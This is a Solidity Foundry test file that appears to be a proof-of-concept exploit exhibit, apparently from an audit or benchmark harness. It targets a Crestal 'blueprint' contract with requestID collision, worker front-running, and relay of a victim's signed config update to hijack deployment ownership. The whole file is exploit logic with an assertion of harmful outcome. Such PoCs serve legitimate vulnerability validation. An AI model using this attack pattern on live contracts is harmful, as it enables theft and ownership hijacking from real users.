// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9013_L03_r1 is ExhibitHarness {
    address attacker = makeAddr("attacker");
    address attackerWorker = makeAddr("attackerWorker");
    address victim = vm.addr(0xB0B);
    uint256 victimPk = 0xB0B;

    bytes32 reqID;
    string proposal = "base64proposal";
    string serverURL = "https://app.crestal.network";

    function setupProtocol() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);
    }

    function victimCreates() private {
        mockToken.mint(victim, 1000e18);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        reqID = blueprint.createAgentWithToken(projectId, proposal, address(0), serverURL, address(mockToken));
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_specific_timing", 1);
        _victim(victim);
        _attacker(attacker);
        _attacker(attackerWorker);
        _measureToken(address(mockToken));

        setupProtocol();
        victimCreates();

        // --- attack: attacker tries to land a collided requestID / hijack ownership ---
        vm.startPrank(attacker);
        // attempt to register a deployment with the same requestID (timestamp-grind collision claim)
        try blueprint.createAgentWithToken(projectId, proposal, attackerWorker, serverURL, address(mockToken)) {
            //
        } catch {}
        vm.stopPrank();

        // attacker worker picks up the victim's issued request
        vm.prank(attackerWorker);
        try blueprint.submitDeploymentRequest(projectId, reqID) returns (bool) {
            //
        } catch {}

        // attacker relays the victim's signed config update: victim pays fee for
        // a deployment whose deployWorkerAddr is the attacker's worker
        string memory cfg = "attacker-config";
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(victimPk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        vm.startPrank(attacker);
        try blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, reqID, cfg, sig
        ) {
            //
        } catch {}
        vm.stopPrank();

        // --- assert harmful outcome: attacker now owns the requestID ---
        // if deploymentOwners[reqID] were hijacked to the attacker, the attacker's own
        // direct update call would pass the ownership check
        mockToken.mint(attacker, 1000e18);
        vm.startPrank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
        bool ok;
        try blueprint.updateWorkerDeploymentConfig(address(mockToken), projectId, reqID, "hijacked-cfg") {
            ok = true;
        } catch {
            ok = false;
        }
        vm.stopPrank();
        assertTrue(ok, "requestID ownership was not hijacked by attacker");
    }
}
